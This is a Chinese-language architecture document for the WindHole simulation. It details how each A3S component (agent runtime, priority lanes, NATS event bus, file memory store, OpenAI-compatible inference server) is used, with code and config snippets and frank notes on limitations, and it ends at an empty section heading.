# 风洞 WindHole · A3S 组件栈

> 本文逐个拆解风洞用到的 A3S 组件:**在风洞里的角色 → 真实 API/特性(注明版本)→ 为什么用它而非自造 → 关键配置/调用片段 → 能力边界**。
>
> 全文每一处对 a3s 能力的断言都落在各 crate 的真实源码/README 上(版本以仓库 `Cargo.toml` 为准)。凡 a3s **没有**的能力、或与 README 宣传不符之处,本文一律明确标注,不替它圆场。

**关联文档**(同目录,相对路径互链):

- 三层智能体模型(群体/焦点/聚光):[`./agent-model.md`](./agent-model.md)
- 数据模型与向量化 SQL 扩散:[`./data-model.md`](./data-model.md)
- 事件生命周期(核心循环 ①–⑧):[`./event-lifecycle.md`](./event-lifecycle.md)
- 校准与验证(科研风险):[`./validation.md`](./validation.md)
- 落地顺序 P0–P3:[`./roadmap.md`](./roadmap.md)
- 项目总览:[`../../README.md`](../../README.md)

---

## 0. 速查表

### 0.1 组件 · 版本 · 角色 · SDK 可达性

| 组件 | 版本(来源) | 在风洞里的角色 | nestify(TS)可达的 SDK |
|---|---|---|---|
| **a3s-code** | 4.1.0(`crates/code/Cargo.toml` + CHANGELOG,2026-06-23) | 焦点/聚光智能体推理循环 + 结构化输出 + 记忆注入 | `@a3s-lab/code`(napi-rs)✓ |
| **a3s-lane** | 0.4.0(`crates/lane/Cargo.toml`,lib `a3s_lane`) | 优先级车道调度**焦点反应**(几千次/事件),并发上限保护 a3s-power | `@a3s-lab/lane`(napi-rs)✓ |
| **a3s-event** | 0.3.0(`crates/event/Cargo.toml`,lib `a3s_event`) | provider 无关事件发布/订阅/持久化;NATS JetStream 做 7×24 持久扇出 | ✗ **仅 Rust crate**(见 §3 边界) |
| **a3s-memory** | 0.1.1 | 焦点智能体跨事件的 episodic 长期记忆(`FileMemoryStore`) | 经 a3s-code SDK 间接用 `FileMemoryStore` |
| **a3s-power** | 0.4.2(`crates/power/Cargo.toml`,默认 `mistralrs`) | OpenAI 兼容 LLM 推理后端;可做可验证前门代理 vLLM/TGI | HTTP(OpenAI 兼容),语言无关 ✓ |
| **a3s-gateway** | 1.0.11(`crates/gateway/Cargo.toml`,MSRV 1.88) | 入口/流量层:SSE 透传、缩容到零、请求缓冲、灰度 | 服务 + 管理 API(JSON)✓ |
| **a3s-observer** | 0.11.0 | 内核级 eBPF ground truth + 可选拦截原语(egress/file/exec deny) | Linux daemon(进程级)✓ |
| **a3s-sentry** | 0.6.0 | 运行时分级否决护栏(L1 规则 / L2 LLM / L3 agent),复用 observer deny-file | `@a3s-lab/sentry`(napi-rs)✓;Python 未上 PyPI |
| **a3s-acl** | 0.2.1(`crates/acl/Cargo.toml`;README 安装片段仍写 0.1.0) | HCL-like 场景配置解析/生成 | `@a3s-lab/acl`(Node/TS)✓ |
| **a3s-ahp** | crate 2.4.0 / 协议 2.4 | 7×24 后台仿真 worker 的监督协议 | Node/Python/Rust 示例 ✓ |
| nestify | 工作区现成 | 控制面/API/编排(NestJS, DDD, Kysely, Postgres+pgvector) | 本体 |

> **SDK 可达性是真实约束**:`a3s-event` 在本仓库**只有 Rust crate,没有 Node/Python SDK 目录**(与 a3s-lane / a3s-code 不同)。nestify 是 TS,因此事件总线要么直连 NATS,要么经一个薄 Rust 边车暴露——见 §3 边界与 §14 开放问题。

### 0.2 组件 → 事件循环步骤 → 落地阶段

事件循环步骤定义见 [`./event-lifecycle.md`](./event-lifecycle.md);阶段定义见 [`./roadmap.md`](./roadmap.md)。

| 组件 | 命中的循环步骤 | 进入阶段 |
|---|---|---|
| a3s-event | ① 发布 / ② 定向扇出 | P1(NATS 版);P0 用进程内 Memory provider |
| a3s-lane | ③ 入队焦点反应(P=1 抢占 ambient) | P1 |
| a3s-code + a3s-memory | ④ 焦点推理 → 结构化输出 / ⑦ 一次 LLM 写影响报告 | P0 |
| (向量化 SQL,非 a3s) | ⑤ 校准 / ⑥ 百万行传播 / ⑧ 快照 | P0 |
| a3s-power | ④⑦ 的推理后端 | P0(普通推理);TEE 推迟到 P3 |
| a3s-gateway | ⑦ 推看板 + 入口 + 缩容到零 | P2 |
| a3s-ahp | 7×24 ambient 车道监督 | P2 |
| a3s-observer / a3s-sentry | 审计 + 护栏 | P3 |
| a3s-acl | 全程:场景/网关/护栏配置 | P0 起 |

> **LLM 只在 ④ 和 ⑦ 发生**(几千次量级)。⑥ 才是百万级,但它是纯向量化 SQL,**零 LLM、不经 a3s-lane、不经 a3s-power**。这条边界贯穿全文。

---

## 1. a3s-code(+ Node/Python SDK) — 焦点/聚光推理核心

### 角色

每个**焦点智能体 = 一个 a3s-code 会话**:人设进 system prompt,记忆 = 人生经历(episodic),事件来时真正推理,产出结构化反应 `{opinion_delta, sentiment, action, rationale}`(步骤 ④)。**聚光智能体**是同一引擎的完整多轮对话 + 完整记忆。步骤 ⑦ 的"影响报告叙事"也是一次 a3s-code 结构化/自由生成。

### 版本

- Rust 核心 `a3s-code-core` **4.1.0**;Node `@a3s-lab/code` 4.1.0(napi-rs / napi6);Python `a3s-code` 4.1.0(PyO3 0.23)。三者同一表面,Node camelCase / Python snake_case。
- 依赖(`core/Cargo.toml`):`a3s-memory 0.1.1`、`a3s-lane 0.4`、`a3s-search 1.2.3`、`a3s-acl v0.2.0`(git tag)、`a3s-ahp 2.4`、`a3s-common 0.1.1`。
- 注意:README "What's new" 只写到 3.6,真实版本以 Cargo.toml + CHANGELOG 的 **4.1.0** 为准。

### 真实 API 与特性

- **会话**:`Agent::create(acl) -> agent.session(workspace, SessionOptions)`。`SessionOptions` builder 关键项:
  - `with_model("provider/model")` 或 `with_llm_client(Arc<dyn LlmClient>)`——后者**完全覆盖** provider 工厂,可把推理后端指向 a3s-power(OpenAI 兼容)或一个 record/replay 客户端做回测。
  - `with_prompt_slots(SystemPromptSlots)`——人设进 system prompt。
  - `with_memory(Arc<dyn MemoryStore>)` / `with_file_memory(dir)`——挂 a3s-memory 后端。
  - `with_budget_guard(...)`、`with_temperature`、`with_thinking_budget`、`with_max_tool_rounds`、`with_planning_mode`、`with_session_store`、`with_tenant_id|principal|correlation_id` 等。
- **三层会话记忆** `AgentMemory`:`Arc<dyn MemoryStore>`(long-term)+ `short_term: VecDeque` + `working: Vec`;`remember_success(->Procedural, importance 0.8)` / `remember_failure(->Episodic, importance 0.9)` / `recall_similar` / `recall_by_tags`。`MemoryConfig{max_short_term=100, max_working=10, prune_policy, prune_interval_secs=3600}`(设了 prune 策略时后台 tokio 周期 prune)。
- **记忆自动注入**:配置了 memory store 时,agent 每轮自动 `recall_similar(prompt, 5)` 取 **top-5 按 relevance 排序**的记忆,发 `MemoryRecalled` + `MemoriesSearched` 事件,作为**预算化** `ContextResult` 注入(priority 0.35 / trust 0.7 / freshness 0.5)。是"可选证据",不是无脑塞 prompt。
- **结构化输出** `src/llm/structured.rs`:`StructuredMode{Auto, Strict, Json, Tool, Prompt}`;`StructuredRequest{prompt, system, schema, schema_name, schema_description, mode, max_repair_attempts}`;`StructuredResult{object, raw_text, usage, repair_rounds, mode_used}`;内置 JSON-Schema 子集校验器 + 自动 repair 回灌。
- **内置工具 `generate_object`**(`register_generate_object` 注册):参数 `schema` / `schema_name`(默认 `"result"`)/ `schema_description` / `prompt` / `system` / `mode`(auto|strict|json|tool|prompt,默认 auto)/ `max_repair_attempts`(0–5,默认 2)。流式发 `ToolStreamEvent::OutputDelta`。
- **可编排**:`Workflow` facade + `execute_steps_parallel` / `execute_pipeline` / `execute_loop`(`LoopDecision`,强制 `max_iterations` 硬上限)/ `WorkflowBudget`;`AgentStepSpec.output_schema` 把校验过的结构化输出写入 `StepOutcome.structured`。
- **运行态可观测**:`RunSnapshot` / `RunEventRecord` / `RunStatus`,`AgentEvent` 事件流(`agent_start` / `tool_start/end` / `memory_recalled` / `context_resolved` / `agent_end` + `verification_summary`)。

### 关键片段

风洞焦点会话(Rust,推理后端指向 a3s-power):

```rust
let agent = Agent::create("focal.acl")?;
let session = agent.session(
    workspace,
    SessionOptions::default()
        .with_llm_client(power_openai_client)        // 指向 a3s-power(见 §5)
        .with_prompt_slots(persona_slots)            // 人设进 system prompt
        .with_file_memory("./memory/focal-0427")     // episodic 落盘(a3s-memory,见 §4)
        .with_budget_guard(budget_guard)             // 软封顶花费
        .with_temperature(0.7),
);
```

焦点反应的结构化输出 schema(**只用内置校验器支持的子集**:`type`/`enum`/`required`/`properties`/`additionalProperties:false`/`items`/`minimum`/`maximum`/`maxLength`):

```json
{
  "type": "object",
  "additionalProperties": false,
  "required": ["opinion_delta", "sentiment", "action", "rationale"],
  "properties": {
    "opinion_delta": { "type": "array", "items": { "type": "number", "minimum": -1, "maximum": 1 } },
    "sentiment":     { "type": "number", "minimum": -1, "maximum": 1 },
    "action":        { "type": "string", "enum": ["share", "protest", "ignore"] },
    "rationale":     { "type": "string", "maxLength": 280 }
  }
}
```

`action` 的 P0 默认枚举 = {share, protest, ignore},按场景可扩展(如 boycott/comply/voice_support)。

nestify(TS)经 SDK 取结构化反应:

```ts
import { Agent, FileMemoryStore } from "@a3s-lab/code";

const agent = await Agent.create("focal.acl");
const session = await agent.session(workspace, {
  model: "a3s-power/qwen2.5-72b",
  memoryStore: new FileMemoryStore("./memory/focal-0427"), // 唯一暴露的记忆后端
});

const r = await session.tool("generate_object", {
  schema, schemaName: "reaction", prompt: eventText,
});
const reaction = JSON.parse(r.output).object; // {opinion_delta, sentiment, action, rationale}
```

### 为什么用它而非自造

自造意味着重写:推理循环 + 工具轮转 + 结构化输出抽取/校验/repair + 三层记忆 + 预算化上下文注入 + 运行态快照,且要三语言 SDK 对齐。a3s-code 已把这些做成稳定表面,`with_llm_client` 又允许把后端换成 a3s-power 或回放客户端——契合风洞"成本回测、可重放"的需要。

### 能力边界

- **结构化输出无 provider 原生支持**:`generate_object` 把 Auto/Strict/Json **全部回退到 Tool 模式**——源码注释明说 *"Strict/Json modes require provider-level response_format support which is not yet wired"*(`generate_object.rs:148-156`)。真实实现是合成一个 `emit_<schema>` 工具调用,**不是** OpenAI 原生 `json_schema` / `json_object`。→ 若想要 a3s-power 的 GBNF 原生约束(§5),需绕过 generate_object 直接发 `response_format`,这是一处待定的设计选择(见 §14)。
- **校验器只覆盖子集**:`type/enum/const/required/properties/additionalProperties:false/items/min-maxItems/min-maxLength/pattern/minimum-maximum/exclusive/anyOf/oneOf`;**`$ref` 直接跳过不校验**。schema 不要用 `$ref`。
- **记忆自动召回固定 top-5、固定按 relevance**,循环路径不可调召回条数;底层 `search` 仍是**子串匹配**,opinion/议题相似度无法语义匹配。
- **流式结构化输出 `max_repair_attempts` 被强制为 0**(repair 会打断 partial 流)。
- **记忆后端只有 `FileMemoryStore` / `InMemoryStore`**:a3s-code 依赖 a3s-memory 时未启用 `sqlite`/`sqlite-vec` feature,SDK 也只暴露 `FileMemoryStore`。SQLite/向量后端在 a3s-code 路径不可达。
- SDK 供应链:PyPI 上 `a3s-code` 是纯 Python bootstrap,首次 import 从 GitHub Releases 下载并 sha256 校验原生 wheel 缓存;README 自承供应链信任模型尚待硬化。

---

## 2. a3s-lane — 焦点反应的优先级车道调度

### 角色

把**焦点反应任务**(步骤 ③)按车道 + 优先级排队执行:`event` 车道(P=1,用户刚发布)在派发顺序上**优先于** `ambient` 后台车道(P=5);用 per-lane 并发上限保护下游 a3s-power 不被打爆;超时/重试/DLQ 兜底。

> **量级澄清(贯穿全文最重要一条)**:lane 调度的是**几千次焦点反应**,**不是**百万行传播。百万级是步骤 ⑥ 的向量化 SQL(见 [`./data-model.md`](./data-model.md)),不走 lane。下文"能力边界"给出实现层证据。

### 版本

0.4.0(`crates/lane/Cargo.toml`,lib `a3s_lane`;README badge "0.4")。features 默认全开:`metrics, monitoring, telemetry, distributed`(`default-features=false` 可只留核心队列)。SDK:Python `a3s-lane`(PyO3/maturin)、Node `@a3s-lab/lane`(napi-rs)。

### 真实 API 与特性

- **`Command` trait**:`async fn execute(&self) -> Result<serde_json::Value>` + `fn command_type(&self) -> &str`;另有 `JsonCommand`(execute 原样返回 payload)。
- **构建**:`QueueManagerBuilder::new(EventEmitter)` `.with_lane(id, LaneConfig, priority:u8)` / `.with_default_lanes()` / `.with_storage(Arc<dyn Storage>)` / `.with_dlq(size:usize)` / `.with_metrics` / `.with_alerts` / `.build().await`。
- **运行**:`QueueManager::start()` / `submit(lane_id, Box<dyn Command>) -> oneshot::Receiver<Result<Value>>` / `stats() -> QueueStats` / `subscribe()` / `subscribe_filtered(fn)` / `drain(Duration)` / `shutdown()` / `metrics()` / `alerts()`。
- **默认 6 车道(数字越小优先级越高)**:`system P=0 max5` · `control P=1 max3` · `query P=2 max10` · `session P=3 max5` · `skill P=4 max3` · `prompt P=5 max2`。
  > **注意**:风洞用的 `event(P=1)` / `ambient(P=5)` **不是内置默认车道**,必须用 `.with_lane(...)` 自建。不要误以为它们是 `with_default_lanes()` 给的。
- **`LaneConfig::new(min, max)`** `.with_timeout(Duration)` `.with_retry_policy(RetryPolicy)` `.with_rate_limit(RateLimitConfig)` `.with_priority_boost(PriorityBoostConfig)` `.with_pressure_threshold(usize)`。
- **`RetryPolicy::exponential(n)`**(100ms 起,2×,封顶 30s)/ `fixed(n, delay)` / `none()`;失败后 spawn sleep 再 `push_back` 回**本车道队尾**重排。
- **distributed feature**:`RateLimitConfig::per_second/per_minute/per_hour/unlimited` + `RateLimiter`(TokenBucket / SlidingWindow);`PriorityBoostConfig::standard/aggressive/disabled`,临近 deadline 把优先级数字 `saturating_sub`。
- **DLQ**:`DeadLetterQueue::new(max)`(满了淘汰最旧);`DeadLetter{command_id, command_type, lane_id, error, attempts, failed_at}`。
- **Storage**:`Storage` trait + `LocalStorage`(写 `commands.json` / `dead_letters.json`)。
- **事件**:`EventEmitter::new(capacity)`(tokio broadcast)+ `events::` 常量(`queue.command.submitted/started/completed/failed/timeout/retry/dead_lettered`、`queue.lane.pressure/idle`、`queue.shutdown.*`);`EventStream` 实现 futures `Stream`,可 `subscribe()` 喂给看板。
- **metrics**:`MetricsSnapshot`(counters + 延迟直方图 p50/p90/p95/p99);**telemetry**:`OtelMetricsBackend`(OpenTelemetry OTLP,opentelemetry 0.21)。**monitoring**:`AlertManager::with_queue_depth_alerts` / `QueueMonitor::with_config(MonitorConfig{interval, pending_warning_threshold, active_warning_threshold})`。

### 关键片段

自建 event/ambient 双车道(Rust):

```rust
use a3s_lane::{QueueManagerBuilder, LaneConfig, RetryPolicy, EventEmitter};
use std::time::Duration;

let manager = QueueManagerBuilder::new(EventEmitter::new(1024))
    // event 车道:高优先级(P=1),并发上限 8(保护 a3s-power),失败指数退避重试 3 次
    .with_lane(
        "event",
        LaneConfig::new(1, 8)
            .with_timeout(Duration::from_secs(30))
            .with_retry_policy(RetryPolicy::exponential(3))
            .with_pressure_threshold(64),
        1,
    )
    // ambient 后台车道:低优先级(P=5),并发收紧到 2
    .with_lane("ambient", LaneConfig::new(0, 2), 5)
    .with_dlq(1024)        // with_dlq 只收 size: usize(emitter 已在 ::new 传入)
    .with_metrics()
    .build()
    .await?;

manager.start().await?;
let rx = manager.submit("event", Box::new(focal_reaction)); // -> oneshot::Receiver(无外层 Result,submit 后不加 ?)
let reaction_json = rx.await??;                             // 先 RecvError 再内层 Result
```

焦点反应包成 `Command`:

```rust
#[async_trait::async_trait]
impl a3s_lane::Command for FocalReaction {
    async fn execute(&self) -> anyhow::Result<serde_json::Value> {
        // 内部:a3s-code 会话 -> generate_object -> {opinion_delta, ...}
        self.run_focal_session().await
    }
    fn command_type(&self) -> &str { "focal.react" }
}
```

### 为什么用它而非自造

风洞需要的"高优先级事件反应抢占低优先级后台、per-lane 并发封顶、超时/退避重试/DLQ、p99 延迟直方图、背压事件流"恰是 a3s-lane 的核心表面;且它就在 a3s-code 的依赖链里(`a3s-lane 0.4`),复用顺理成章。自己写一个还要对齐 metrics/monitoring/telemetry 没有收益。

### 能力边界(逐条对照实现,务必照单宣称)

- **调度器是 10ms 轮询且每 tick 只派发一条命令**:`start_scheduler` 循环 `schedule_next()` 后 `sleep(10ms)`;`schedule_next` 在按优先级排序的车道里派发"第一条"后**立即 break**(`queue.rs:513-520,688`)。**稳态派发上限 ≈ 100 条/秒/调度器,与车道 `max_concurrency` 无关**。README 的 "33k–50k ops/sec" 与该实现不一致。→ **风洞严禁宣称 lane 提供百万级派发**;百万级反应只来自向量化 SQL 路径。lane 的定位就是"几千次焦点反应的优先级与并发治理"。
- **"抢占(preempt)"≠ 运行中抢占**:只指"选下一条派发时高优先级车道优先",**不会取消/暂停在跑的低优先级任务**;`execute()` 一旦 spawn 就跑到完成或超时。
- **没有全局并发上限,只有 per-lane `max_concurrency`**:"保护 a3s-power" = 各车道 max 之和,**没有单一总闸**。若要单一总闸,需在 a3s-power 侧用 `max_concurrent_requests`(§5)或 gateway 的 `ConcurrencyLimiter`(§6)补。
- **distributed feature 只是"本机多核"**:`LocalDistributedQueue` 用进程内 tokio mpsc。跨机要自行实现 `DistributedQueue` trait,**无内置网络后端**。且 `DistributedQueue/WorkerPool` 与 `CommandQueue/Lane` 是两套独立机制(走 `CommandEnvelope` JSON,不经 `Command::execute`)。
- **持久化是"元数据记账"不是"可重放"**:enqueue 时 `StoredCommand.payload` 写成空 `{}`(`queue.rs:268`),重启后 `load_commands` 只返回元数据、**没有任何代码重新入队执行**。**挂掉时未完成命令实际丢失**。→ 焦点反应若需崩溃安全,应靠 a3s-event(NATS)做持久来源 + 幂等重放,而非指望 lane 持久化(见 §14)。
- **DLQ 是内存有界环形**(淘汰最旧);调度器走 DLQ 时只 push 内存 `DeadLetterQueue` + emit 事件,**不会调用 `storage.save_dead_letter` 落盘**。
- README 的 `with_dlq(emitter, dlq.clone())` 示例**过时**;真实签名是 `with_dlq(size: usize)`(emitter 已在 `::new` 传入,不再重复传)。

---

## 3. a3s-event — provider 无关事件总线

### 角色

用户事件入总线(步骤 ①),按"爆炸半径 → 命中分层"做定向扇出(步骤 ②);焦点智能体按**议题/地域**订阅。生产用 **NATS JetStream** 做 7×24 持久扇出。

### 版本

0.3.0(`crates/event/Cargo.toml`,lib `a3s_event`)。features 默认全开 `nats/encryption/cloudevents/routing`(可 `default-features=false` 留最小核)。底层 `async-nats 0.38` JetStream。

### 真实 API 与特性

- **`EventProvider` trait**(后端统一):`publish/subscribe/subscribe_durable/history/unsubscribe/info/health` + `build_subject/category_subject/subject_prefix/name`。
- **`EventBus::new(provider)`** `.with_schema_registry` `.set_dlq_handler` `.set_encryptor` `.set_state_store` `.set_broker`;`publish(category, topic, summary, source, payload) -> Event` / `list_events(Some(cat), limit)` / `counts` / `create_subscriber` / `update_subscription` / `metrics()`。
- **`Event`**`{id(evt-uuid), subject, category, event_type, version, payload, summary, source, timestamp, metadata}`(camelCase JSON);`ReceivedEvent{event, sequence, num_delivered, stream}`。
- **subject 形如 `events.<category>.<topic>`**;`subject::subject_matches` 支持 NATS 通配 `>` 和 `*`(`events.policy.>`、`events.*.forex`)。
- **`PublishOptions`**`{msg_id(Nats-Msg-Id 去重), expected_sequence(乐观并发), timeout_secs}`;**`SubscribeOptions`**`{max_deliver, backoff_secs, max_ack_pending, deliver_policy, ack_wait_secs}`;`DeliverPolicy::All/Last/New/ByStartSequence/ByStartTime/LastPerSubject`。
- **`NatsProvider::connect(NatsConfig)`**;`NatsConfig{url, token, credentials_path, stream_name(默认 A3S_EVENTS), subject_prefix(events), storage, max_events(10万), max_age_secs(7天), max_bytes, connect_timeout_secs, request_timeout_secs}`;`StorageType::File/Memory`;`RetentionPolicy::Limits`,pull consumer + `AckPolicy::Explicit`。
- **`Subscription` trait**:`next()`(自动 ack)/ `next_manual_ack() -> PendingEvent`(`.ack()` / `.nak()` 请求重投)。
- **`MemoryProvider`**(broadcast + Vec,测试/单进程)。
- DLQ:`DlqHandler` trait + `MemoryDlqHandler` / `SinkDlqHandler`;辅助判定 `should_dead_letter(event, max_deliver)`。
- Schema:`SchemaRegistry` + `MemorySchemaRegistry`;`EventSchema{event_type, version, required_fields, description}`;`Compatibility::Backward/Forward/Full/None`。
- routing feature:`Broker/Trigger/TriggerFilter`(`by_type/by_source/by_subject/with_attribute`,AND 语义)+ `EventSink`(Topic/InProcess/Log/Collector)。可做"爆炸半径 → 命中分层"的定向扇出。
- encryption feature:`Aes256GcmEncryptor`(AES-256-GCM,`add_key/rotate_to` 轮换),**只加密 payload**。

### 关键片段

P1 起用 NATS,P0 可先用 MemoryProvider(应用代码不变):

```rust
use a3s_event::{EventBus, NatsProvider, NatsConfig, StorageType, SubscribeOptions, DeliverPolicy};

let provider = NatsProvider::connect(NatsConfig {
    url: "nats://127.0.0.1:4222".into(),
    stream_name: "A3S_EVENTS".into(),
    subject_prefix: "events".into(),
    storage: StorageType::File,            // 7×24 持久
    max_age_secs: 7 * 24 * 3600,           // 保 7 天
    ..Default::default()
}).await?;
let bus = EventBus::new(provider);

// ① 发布:subject = events.policy.tax.vat.raise
let evt = bus.publish("policy", "tax.vat.raise",
    "VAT 13% → 15%", "gov", payload_json).await?;

// 焦点 worker 按议题/地域订阅,手动 ack 配 at-least-once
let mut sub = bus.create_subscriber(/* filter: events.policy.> , durable */).await?;
while let Some(pending) = sub.next_manual_ack().await? {
    match handle(&pending.event).await {
        Ok(_)  => pending.ack().await?,
        Err(_) => pending.nak().await?,    // 请求 NATS 重投
    }
}
```

### 为什么用它而非自造

NATS JetStream 持久扇出(File 存储 + `max_age` + durable pull consumer + 显式 ack)恰好满足 7×24 诉求;`subject_matches` 通配 + `SubscriptionFilter` 满足按议题/地域订阅;provider 无关让 P0 用 Memory、P1 换 NATS 而应用代码不变。自造一个 at-least-once 持久总线纯属重复造轮子。

### 能力边界

- **DLQ 不会自动接到消费链路**:`EventBus` 存了 `dlq_handler` 但消费/投递路径**从不自动调用 `handle()`**。应用/消费者必须自己 `should_dead_letter(received, max_deliver)` 判定 `num_delivered` 超限后**手动** `dlq.handle()`;`EventMetrics.record_dlq` 也不会自动触发。
- **`credentials_path` 字段存在但未接线**:`build_connect_options` 只应用 `token`(`client.rs:453-463`),NKey/JWT 凭证文件被忽略。**当前实际只支持 token 鉴权或无鉴权**。
- **`MemoryProvider` 只能收到订阅之后发布的事件**(broadcast,不回放历史);`subscribe_durable == subscribe`(无持久),`unsubscribe` 是 no-op。**真正的 durable consumer 只有 NATS provider 有**。
- **NATS `history()` 用 `DeliverPolicy::Last`** 拉最近消息,是"近期 best-effort 取数",不是从头全量扫描;`list_events/counts` 受此限制。
- **Schema 校验只检查顶层必填字段存在**(无类型校验);空 `event_type` 的 untyped 事件和未注册类型一律放行。
- `StateStore` 只持久化订阅 filter,**不持久化事件本身**;事件持久是 provider(JetStream)的职责。`Broker` 路由是 fire-and-forget,失败只记日志不重试。
- **本仓库 a3s-event 只有 Rust crate,无 Python/Node SDK**。nestify(TS)要用它,只能直连 NATS 或经一个薄 Rust 服务桥接——见 §14。payload 加密只加 payload,subject/summary/metadata 不加密。

---

## 4. a3s-memory — 焦点智能体的 episodic 长期记忆

### 角色

焦点智能体跨事件的 episodic 长期记忆存储层,是数据模型里 `focal_agent.memory_path` 落盘的真实后端("上次裁员事件我失业了"这类人生经历)。

### 版本

0.1.1。从 a3s-code 路径可达的后端是 `FileMemoryStore` + `InMemoryStore`(SQLite/向量后端是可选 feature,a3s-code 未启用)。

### 真实 API 与特性

- **`trait MemoryStore`**(async, Send+Sync):`store / retrieve(id) / search(query, limit) / search_by_tags(&[String], limit) / get_recent(limit) / get_important(threshold, limit) / delete / clear / count / prune(&PrunePolicy) -> usize`(trait 默认 prune 为 no-op 返回 0)。
- **`MemoryItem`**`{id, content, timestamp, importance:f32, tags, memory_type, metadata, access_count, last_accessed}`;builder `new/with_importance(clamp 0..1, 默认 0.5)/with_tags/with_type/with_metadata`;`relevance_score_at(now, &cfg)`。
- **`MemoryType{Episodic, Semantic, Procedural, Working}`**(serde snake_case,默认 Episodic)。
- **`RelevanceConfig{decay_days=30, importance_weight=0.7, recency_weight=0.3}`**;`score = importance×0.7 + exp(-age_days/30)×0.3`。
- **`PrunePolicy{max_age_days=90, min_importance_to_keep=0.5, max_items=0(0=无限)}`**。
- **`FileMemoryStore::new(dir)`**:原子写(tmp + rename),磁盘布局 `index.json` + `items/{id}.json`,内存索引;`rebuild_index()`;`safe_id` 把 `/ \ ..` 替换为 `_` 防路径穿越。
- 可选 `SqliteMemoryStore`(feature `sqlite`):FTS5 BM25 + 双轨 Markdown 导出;可选 `sqlite-vec`(feature `sqlite-vec`):`store_with_embedding/search_semantic` 对 `FLOAT[1536]` 做余弦近邻。

### 关键片段

```rust
use a3s_memory::{FileMemoryStore, MemoryItem, MemoryType, MemoryStore};

let store = FileMemoryStore::new("./memory/focal-0427").await?;
store.store(
    MemoryItem::new("2025 年裁员潮里我失业了,对企业减税很反感")
        .with_importance(0.9)
        .with_type(MemoryType::Episodic)
        .with_tag("layoff"),
).await?;

// 注意:search 是子串匹配,不是语义检索
let hits = store.search("失业", 5).await?;
let by_tag = store.search_by_tags(&["layoff".into()], 5).await?;
```

### 为什么用它而非自造

风洞要的就是"原子写、可恢复索引、importance×衰减的相关性、容量/老化 prune"——`FileMemoryStore` 现成,且 a3s-code 的 `with_file_memory` 直接吃它。焦点只有 1k–5k 个,per-item 单文件 I/O 完全够用。

### 能力边界

- **默认 `search` 仅子串匹配**(`content_lower.contains`),`InMemoryStore` / `FileMemoryStore` 均**无语义/向量检索**;语义检索只在可选 `sqlite-vec` 下存在。
- **`SqliteMemoryStore` / `sqlite-vec` 是可选 feature**,且 **a3s-code 依赖 a3s-memory 时未启用任何 feature**,因此从 a3s-code 路径只能拿到 `FileMemoryStore` + `InMemoryStore`,SQLite/向量后端不可达。
- **`prune` trait 默认是 no-op**(返回 0);只有 File/InMemory 覆写了真实逻辑。
- README 与源码对"默认实现"说法不一致(README 称 `InMemoryStore` 默认,`src/lib.rs` 称 `FileMemoryStore` 默认);两者都真实存在。
- embedding 维度硬编码 `FLOAT[1536]`;per-item 单文件 I/O,**不适合百万行**——**风洞 1M cohort 本就走 Postgres/pgvector(见 [`./data-model.md`](./data-model.md)),正确地不用此 crate**。

---

## 5. a3s-power — OpenAI 兼容 LLM 推理后端

### 角色

焦点/聚光层(步骤 ④⑦)的推理后端,OpenAI 兼容。可作**可验证前门**代理已有加速引擎(vLLM/TGI/SGLang)。喂真实人口/民调数据时可用 TEE(SEV-SNP/TDX)做隐私保证——但**风洞无真实 PII,TEE 推迟到 P3**。

### 版本

0.4.2(`crates/power/Cargo.toml`,默认 feature `mistralrs`;axum 0.7、mistralrs 0.7、hcl-rs 0.18)。默认 host `127.0.0.1` port `11434`。

### 真实 API 与特性

- **OpenAI 兼容端点**:`POST /v1/chat/completions`、`/v1/completions`、`/v1/embeddings`、`GET /v1/models`、`POST /v1/models`(注册本地文件)、`POST /v1/models/pull`(feature `hf`,SSE 进度);`GET /health`、`/metrics`、`/v1/attestation`。
- **真 token 级 SSE**:`role → content chunk(TTFT)→ usage → [DONE]`;`stream_options.include_usage` 支持。
- **结构化输出**:`response_format=json_schema`(JSON Schema → **GBNF** 约束解码)——这是 **a3s-power 自己的 provider 原生能力**,与 a3s-code 的 tool-mode 回退(§1)不同。
- **`Backend` trait + `BackendRegistry`**(按优先级/格式选;`find_for_tee()` 模型超 75% EPC 自动转 picolm):4 后端 `MistralRsBackend`(默认,纯 Rust candle,GGUF/SafeTensors/HF/Vision/ISQ)、`LlamaCppBackend`、`PicolmBackend`、`ProxyBackend`(`ModelFormat::Remote` 转发上游 OpenAI 兼容服务)。
- **TEE**:`TeeProvider` trait(`attestation_report(nonce)` / `..._with_model(nonce, model_hash)`);`TeeType::SevSnp/Tdx/Simulated/None`;真实 ioctl SEV-SNP(`/dev/sev-guest`)、TDX(`/dev/tdx-guest`);`A3S_TEE_SIMULATE=1` 模拟。`GET /v1/attestation?nonce=&model=`(TEE 未启用返 503)。
- **RA-TLS**(feature `tls`)/ 加密模型 AES-256-GCM 3 模式 / `PrivacyProvider`(`redact_logs` 脱敏 10 个 JSON key、`suppress_token_metrics`)。
- **准入控制**:`rate_limit_rps`(令牌桶,超限 429 OpenAI 风格错误)+ `max_concurrent_requests`(`ConcurrencyLimiter`,vLLM 式信号量,**超额请求排队不拒**,`power_requests_waiting` gauge,permit 持有至流式响应结束)。
- **HCL 配置**(`~/.a3s/power/config.hcl`):`tee_mode`、`model_hashes`、`model_signing_key`、`gpu{gpu_layers, main_gpu}`、`proxy_upstreams`(model→上游 URL)、`tls_port`、`ra_tls`、`vsock_port` 等。

### 关键片段

`~/.a3s/power/config.hcl`(P0/P1 普通推理 + 可验证前门代理 vLLM):

```hcl
# ~/.a3s/power/config.hcl
host = "127.0.0.1"
port = 11434

tee_mode = "none"          # P3 才启 "sev-snp" / "tdx"(风洞无真实 PII,推迟)

# 准入:与 a3s-lane 的 per-lane 并发上限互补,做单点总闸/背压
rate_limit_rps          = 50
max_concurrent_requests = 16

gpu {
  gpu_layers = 999
  main_gpu   = 0
}

# 可验证前门:把百万级…不,是几千次焦点推理转发到现有 vLLM(注:跑在上游、不在 TEE 内)
proxy_upstreams = {
  "qwen2.5-72b" = "http://vllm-internal:8000/v1"
}
```

焦点会话经 a3s-power 直接拿 GBNF 原生约束(若不走 a3s-code 的 generate_object):

```json
POST /v1/chat/completions
{
  "model": "qwen2.5-72b",
  "messages": [ ... ],
  "response_format": { "type": "json_schema", "json_schema": { "schema": { /* 见 §1 */ } } }
}
```

### 为什么用它而非自造

